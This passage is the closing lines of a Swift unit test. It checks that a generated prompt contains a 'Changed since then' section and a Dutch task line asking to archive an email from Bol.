        #expect(mind.prompts[0].contains("Changed since then"))
        #expect(mind.prompts[0].contains("Task: Archiveer de mail van Bol"))
    }
}
